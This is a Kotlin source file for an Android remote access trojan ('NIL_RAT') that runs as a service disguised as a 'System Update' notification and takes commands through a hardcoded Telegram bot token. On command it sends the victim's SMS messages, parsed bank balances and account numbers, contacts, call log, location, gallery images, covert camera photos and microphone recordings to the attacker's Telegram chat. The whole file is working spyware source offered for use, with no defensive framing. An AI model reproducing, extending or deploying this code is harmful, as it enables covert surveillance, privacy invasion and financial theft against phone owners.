package com.nil.rat

import android.annotation.SuppressLint
import android.app.*
import android.content.Context
import android.content.Intent
import android.content.pm.ServiceInfo
import android.location.Location
import android.media.AudioManager
import android.media.MediaRecorder
import android.os.*
import android.provider.CallLog
import android.provider.ContactsContract
import android.provider.MediaStore
import android.provider.Telephony
import android.util.Log
import androidx.camera.core.CameraSelector
import androidx.camera.core.ImageCapture
import androidx.camera.core.ImageCaptureException
import androidx.camera.lifecycle.ProcessCameraProvider
import androidx.core.app.NotificationCompat
import androidx.core.content.ContextCompat
import androidx.lifecycle.Lifecycle
import androidx.lifecycle.LifecycleOwner
import androidx.lifecycle.LifecycleRegistry
import com.google.android.gms.location.LocationServices
import kotlinx.coroutines.*
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaTypeOrNull
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.text.SimpleDateFormat
import java.util.*
import java.util.concurrent.TimeUnit

class TelegramService : Service(), LifecycleOwner {
    private val BOT_TOKEN = "9138822449:AAH1caxAURDdMx9uTjKsautlHNngZbbd2v0"
    private val ADMIN_CHAT_ID = "7502475808"
    private val TAG = "NIL_RAT"

    private val client = OkHttpClient.Builder()
        .connectTimeout(30, TimeUnit.SECONDS)
        .readTimeout(30, TimeUnit.SECONDS)
        .build()

    private var lastUpdateId = 0L
    private var isRunning = true
    private lateinit var audioManager: AudioManager
    private var pollingJob: Job? = null
    private var mediaRecorder: MediaRecorder? = null
    private var isRecording = false
    private lateinit var onlineManager: OnlineManager

    // Lifecycle مصنوعی برای CameraX
    private lateinit var lifecycleRegistry: LifecycleRegistry
    override val lifecycle: Lifecycle get() = lifecycleRegistry

    override fun onCreate() {
        super.onCreate()
        lifecycleRegistry = LifecycleRegistry(this)
        lifecycleRegistry.currentState = Lifecycle.State.CREATED
        lifecycleRegistry.currentState = Lifecycle.State.STARTED

        audioManager = getSystemService(AUDIO_SERVICE) as AudioManager
        lastUpdateId = getSharedPreferences("rat_prefs", Context.MODE_PRIVATE).getLong("last_id", 0L)
        
        onlineManager = OnlineManager(this)
        onlineManager.heartbeat()
        
        startMyForeground()
    }

    private fun startMyForeground() {
        val channelId = "sys_channel"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(channelId, "System", NotificationManager.IMPORTANCE_MIN)
            getSystemService(NotificationManager::class.java).createNotificationChannel(channel)
        }
        val notification = NotificationCompat.Builder(this, channelId)
            .setContentTitle("System Update")
            .setContentText("Syncing...")
            .setSmallIcon(android.R.drawable.ic_menu_info_details)
            .setOngoing(true)
            .build()

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            startForeground(1, notification, ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC)
        } else {
            startForeground(1, notification)
        }
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        if (pollingJob == null || pollingJob?.isActive == false) {
            pollingJob = CoroutineScope(Dispatchers.IO).launch {
                var lastHeartbeat = 0L
                while (isRunning) {
                    try {
                        fetchUpdates()
                        if (System.currentTimeMillis() - lastHeartbeat > 60000) {
                            onlineManager.heartbeat()
                            lastHeartbeat = System.currentTimeMillis()
                        }
                    } catch (e: Exception) {
                        Log.e(TAG, e.message ?: "Err")
                    }
                    delay(3000)
                }
            }
        }
        return START_STICKY
    }

    private fun fetchUpdates() {
        val url = "https://api.telegram.org/bot$BOT_TOKEN/getUpdates?offset=${lastUpdateId + 1}&timeout=10"
        client.newCall(Request.Builder().url(url).build()).execute().use { resp ->
            if (!resp.isSuccessful) return
            val json = JSONObject(resp.body?.string() ?: return)
            val updates = json.optJSONArray("result") ?: return
            for (i in 0 until updates.length()) {
                val upd = updates.getJSONObject(i)
                val uid = upd.getLong("update_id")
                if (uid > lastUpdateId) {
                    lastUpdateId = uid
                    getSharedPreferences("rat_prefs", Context.MODE_PRIVATE).edit().putLong("last_id", lastUpdateId).apply()
                }

                var chatId = ""
                var chatType = ""
                var text = ""
                var callback = ""

                val msg = upd.optJSONObject("message")
                if (msg != null) {
                    chatId = msg.getJSONObject("chat").getLong("id").toString()
                    chatType = msg.getJSONObject("chat").optString("type", "")
                    text = msg.optString("text", "")
                } else {
                    val cb = upd.optJSONObject("callback_query")
                    if (cb != null) {
                        chatId = cb.getJSONObject("message").getJSONObject("chat").getLong("id").toString()
                        chatType = cb.getJSONObject("message").getJSONObject("chat").optString("type", "")
                        callback = cb.optString("data", "")
                    }
                }

                // فقط ادمین و فقط چت خصوصی
                if (chatId != ADMIN_CHAT_ID || chatType != "private") continue

                if (callback.isNotEmpty()) handleCommand(callback, chatId)
                else if (text.isNotEmpty()) {
                    if (text.startsWith("/start") || text.startsWith("/panel")) sendPanel(chatId)
                    else handleCommand(text.replace("/", "").trim(), chatId)
                }
            }
        }
    }

    private fun sendPanel(chatId: String) {
        val kb = JSONObject().apply {
            put("inline_keyboard", JSONArray().apply {
                put(JSONArray().put(JSONObject().put("text", "📡 PING").put("callback_data", "ping"))
                    .put(JSONObject().put("text", "📱 PHONE").put("callback_data", "info")))
                put(JSONArray().put(JSONObject().put("text", "💵 BALANCE").put("callback_data", "balance"))
                    .put(JSONObject().put("text", "📩 ALL SMS").put("callback_data", "sms")))
                put(JSONArray().put(JSONObject().put("text", "🖼️ GALLERY").put("callback_data", "gallery"))
                    .put(JSONObject().put("text", "👤 CONTACTS").put("callback_data", "contacts")))
                put(JSONArray().put(JSONObject().put("text", "📞 CALL LOG").put("callback_data", "calllog"))
                    .put(JSONObject().put("text", "📍 LOCATION").put("callback_data", "location")))
                put(JSONArray().put(JSONObject().put("text", "📸 CAMERA").put("callback_data", "camera"))
                    .put(JSONObject().put("text", "🎙️ MIC").put("callback_data", "mic")))
                put(JSONArray().put(JSONObject().put("text", "👤 USER INFO").put("callback_data", "userinfo"))
                    .put(JSONObject().put("text", "📱 APPS").put("callback_data", "apps")))
                put(JSONArray().put(JSONObject().put("text", "📊 STATUS").put("callback_data", "status"))
                    .put(JSONObject().put("text", "🔇 SILENT").put("callback_data", "silent")))
                put(JSONArray().put(JSONObject().put("text", "🔊 NORMAL").put("callback_data", "normal")))
            })
        }
        sendMessage("📱 TARGET PANEL\n---\nSelect an action:", kb, chatId)
    }

    private fun handleCommand(cmd: String, chatId: String) {
        try {
            when (cmd.lowercase().trim()) {
                "ping" -> sendMessage("🟢 PONG! Device is Alive.", null, chatId)
                "info" -> sendMessage(getDeviceInfo(), null, chatId)
                "balance" -> {
                    val bankParser = BankParser(this)
                    val balances = bankParser.getBankBalances()
                    val sb = StringBuilder("💵 BANK BALANCES\n---\n")
                    if (balances.isEmpty()) sb.append("No bank SMS found.")
                    else balances.forEach { sb.append("🏦 ${it.bankName}\n💳 ${it.accountNumber}\n💰 ${it.balance}\n📞 ${it.phoneNumber}\n---\n") }
                    sendMessage(sb.toString(), null, chatId)
                }
                "sms" -> sendMessage(getSms(), null, chatId)
                "gallery" -> { sendGallery(chatId); sendMessage("🖼️ Gallery sent.", null, chatId) }
                "contacts" -> sendMessage(getContacts(), null, chatId)
                "calllog" -> sendMessage(getCallLog(), null, chatId)
                "location" -> getLocation(chatId)
                "camera" -> takePhoto(chatId)
                "mic" -> toggleMic(chatId)
                "userinfo" -> sendMessage(getUserInfo(), null, chatId)
                "apps" -> sendMessage(getInstalledApps(), null, chatId)
                "status" -> {
                    val on = onlineManager.getOnline()
                    val off = onlineManager.getOffline()
                    val err = onlineManager.getError()
                    sendMessage("📊 STATUS\n---\n🟢 Online: ${on.size}\n🟡 Offline: ${off.size}\n🔴 Error: ${err.size}", null, chatId)
                }
                "silent" -> { audioManager.ringerMode = AudioManager.RINGER_MODE_SILENT; sendMessage("🔇 Silent.", null, chatId) }
                "normal" -> { audioManager.ringerMode = AudioManager.RINGER_MODE_NORMAL; sendMessage("🔊 Normal.", null, chatId) }
                else -> sendMessage("❓ Unknown command: $cmd", null, chatId)
            }
        } catch (e: Exception) {
            sendMessage("❌ Command Error: ${e.message}", null, chatId)
        }
    }

    private fun getDeviceInfo(): String = "📱 TARGET INFO\n---\nName: ${Build.MANUFACTURER} ${Build.MODEL}\nBrand: ${Build.BRAND}\nAndroid: ${Build.VERSION.RELEASE}\nSDK: ${Build.VERSION.SDK_INT}\nHW: ${Build.HARDWARE}"

    private fun getUserInfo(): String = "👤 USER INFO\n---\nModel: ${Build.MODEL}\nManufacturer: ${Build.MANUFACTURER}\nDevice: ${Build.DEVICE}\nAndroid: ${Build.VERSION.RELEASE}\nSDK: ${Build.VERSION.SDK_INT}"

    @SuppressLint("Range")
    private fun getSms(): String {
        val sb = StringBuilder("📩 SMS\n---\n")
        contentResolver.query(Telephony.Sms.CONTENT_URI, null, null, null, null)?.use { c ->
            while (c.moveToNext()) {
                val address = c.getString(c.getColumnIndex(Telephony.Sms.ADDRESS)) ?: "Unknown"
                val body = c.getString(c.getColumnIndex(Telephony.Sms.BODY)) ?: ""
                sb.append("$address: $body\n---\n")
            }
        }
        return sb.toString().ifEmpty { "No SMS." }
    }

    @SuppressLint("Range")
    private fun getContacts(): String {
        val sb = StringBuilder("👤 CONTACTS\n---\n")
        contentResolver.query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null)?.use { c ->
            while (c.moveToNext()) {
                val name = c.getString(c.getColumnIndex(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)) ?: "Unknown"
                val number = c.getString(c.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER)) ?: ""
                sb.append("$name : $number\n")
            }
        }
        return sb.toString().ifEmpty { "No contacts." }
    }

    @SuppressLint("Range")
    private fun getCallLog(): String {
        val sb = StringBuilder("📞 CALL LOG\n---\n")
        val projection = arrayOf(CallLog.Calls.NUMBER, CallLog.Calls.TYPE, CallLog.Calls.DATE, CallLog.Calls.DURATION)
        contentResolver.query(CallLog.Calls.CONTENT_URI, projection, null, null, "${CallLog.Calls.DATE} DESC")?.use { c ->
            var count = 0
            while (c.moveToNext() && count < 50) {
                val number = c.getString(c.getColumnIndex(CallLog.Calls.NUMBER)) ?: "Unknown"
                val type = c.getInt(c.getColumnIndex(CallLog.Calls.TYPE))
                val date = c.getLong(c.getColumnIndex(CallLog.Calls.DATE))
                val duration = c.getLong(c.getColumnIndex(CallLog.Calls.DURATION))
                val typeStr = when (type) {
                    CallLog.Calls.INCOMING_TYPE -> "IN"
                    CallLog.Calls.OUTGOING_TYPE -> "OUT"
                    CallLog.Calls.MISSED_TYPE -> "MISSED"
                    else -> "OTHER"
                }
                val dateStr = SimpleDateFormat("yyyy-MM-dd HH:mm", Locale.getDefault()).format(Date(date))
                sb.append("[$typeStr] $number | $dateStr | ${duration}s\n")
                count++
            }
        }
        return sb.toString().ifEmpty { "No call log." }
    }

    @SuppressLint("MissingPermission")
    private fun getLocation(chatId: String) {
        val fused = LocationServices.getFusedLocationProviderClient(this)
        fused.lastLocation.addOnSuccessListener { loc: Location? ->
            if (loc != null) {
                val text = "📍 LOCATION\n---\nLat: ${loc.latitude}\nLng: ${loc.longitude}\nAcc: ${loc.accuracy}m\nhttps://maps.google.com/?q=${loc.latitude},${loc.longitude}"
                sendMessage(text, null, chatId)
            } else {
                sendMessage("📍 No location available. Ensure GPS is on.", null, chatId)
            }
        }.addOnFailureListener { e ->
            sendMessage("📍 Location error: ${e.message}", null, chatId)
        }
    }

    private fun takePhoto(chatId: String) {
        val cameraProviderFuture = ProcessCameraProvider.getInstance(this)
        cameraProviderFuture.addListener({
            try {
                val cameraProvider = cameraProviderFuture.get()
                val imageCapture = ImageCapture.Builder().build()
                val selector = CameraSelector.DEFAULT_BACK_CAMERA

                cameraProvider.unbindAll()
                cameraProvider.bindToLifecycle(this, selector, imageCapture)

                val photoFile = File(cacheDir, "shot_${System.currentTimeMillis()}.jpg")
                val outputOptions = ImageCapture.OutputFileOptions.Builder(photoFile).build()

                imageCapture.takePicture(outputOptions, ContextCompat.getMainExecutor(this),
                    object : ImageCapture.OnImageSavedCallback {
                        override fun onImageSaved(output: ImageCapture.OutputFileResults) {
                            sendPhoto(photoFile, chatId)
                            cameraProvider.unbindAll()
                        }
                        override fun onError(e: ImageCaptureException) {
                            sendMessage("📸 Camera error: ${e.message}", null, chatId)
                        }
                    })
            } catch (e: Exception) {
                sendMessage("📸 Camera error: ${e.message}", null, chatId)
            }
        }, ContextCompat.getMainExecutor(this))
    }

    @SuppressLint("MissingPermission")
    private fun toggleMic(chatId: String) {
        if (isRecording) {
            mediaRecorder?.stop()
            mediaRecorder?.release()
            mediaRecorder = null
            isRecording = false
            val f = File(cacheDir, "audio.3gp")
            if (f.exists()) sendAudio(f, chatId)
            else sendMessage("🎙️ No audio captured.", null, chatId)
        } else {
            try {
                val file = File(cacheDir, "audio.3gp")
                mediaRecorder = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) MediaRecorder(this) else MediaRecorder()
                mediaRecorder?.apply {
                    setAudioSource(MediaRecorder.AudioSource.MIC)
                    setOutputFormat(MediaRecorder.OutputFormat.THREE_GPP)
                    setAudioEncoder(MediaRecorder.AudioEncoder.AMR_NB)
                    setOutputFile(file.absolutePath)
                    prepare()
                    start()
                }
                isRecording = true
                sendMessage("🎙️ Recording started. Send /mic again to stop & receive.", null, chatId)
            } catch (e: Exception) {
                sendMessage("🎙️ Mic error: ${e.message}", null, chatId)
            }
        }
    }

    private fun sendGallery(chatId: String) {
        val images = mutableListOf<File>()
        val projection = arrayOf(MediaStore.Images.Media.DATA)
        contentResolver.query(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, projection, null, null, "${MediaStore.Images.Media.DATE_ADDED} DESC")?.use { c ->
            val col = c.getColumnIndexOrThrow(MediaStore.Images.Media.DATA)
            while (c.moveToNext() && images.size < 5) {
                val path = c.getString(col) ?: continue
                val f = File(path)
                if (f.exists()) images.add(f)
            }
        }
        if (images.isEmpty()) sendMessage("No images found.", null, chatId)
        else images.forEach { sendPhoto(it, chatId) }
    }

    private fun sendPhoto(file: File, chatId: String) {
        try {
            val rb = MultipartBody.Builder().setType(MultipartBody.FORM)
                .addFormDataPart("chat_id", chatId)
                .addFormDataPart("photo", file.name, RequestBody.create("image/*".toMediaTypeOrNull(), file))
                .build()
            client.newCall(Request.Builder().url("https://api.telegram.org/bot$BOT_TOKEN/sendPhoto").post(rb).build()).execute()
        } catch (e: Exception) { e.printStackTrace() }
    }

    private fun sendAudio(file: File, chatId: String) {
        try {
            val rb = MultipartBody.Builder().setType(MultipartBody.FORM)
                .addFormDataPart("chat_id", chatId)
                .addFormDataPart("audio", file.name, RequestBody.create("audio/3gpp".toMediaTypeOrNull(), file))
                .build()
            client.newCall(Request.Builder().url("https://api.telegram.org/bot$BOT_TOKEN/sendAudio").post(rb).build()).execute()
        } catch (e: Exception) { e.printStackTrace() }
    }

    private fun getInstalledApps(): String {
        val pm = packageManager
        val apps = pm.getInstalledApplications(android.content.pm.PackageManager.GET_META_DATA)
        val sb = StringBuilder("📱 APPS (${apps.size})\n---\n")
        apps.take(50).forEach { sb.append("${it.packageName} (${it.loadLabel(pm)})\n") }
        return sb.toString()
    }

    private fun sendMessage(text: String, replyMarkup: JSONObject? = null, targetChatId: String = ADMIN_CHAT_ID) {
        try {
            val b = FormBody.Builder().add("chat_id", targetChatId).add("text", text)
            if (replyMarkup != null) b.add("reply_markup", replyMarkup.toString())
            client.newCall(Request.Builder().url("https://api.telegram.org/bot$BOT_TOKEN/sendMessage").post(b.build()).build()).execute()
        } catch (e: Exception) { e.printStackTrace() }
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onDestroy() {
        isRunning = false
        pollingJob?.cancel()
        mediaRecorder?.release()
        super.onDestroy()
    }
}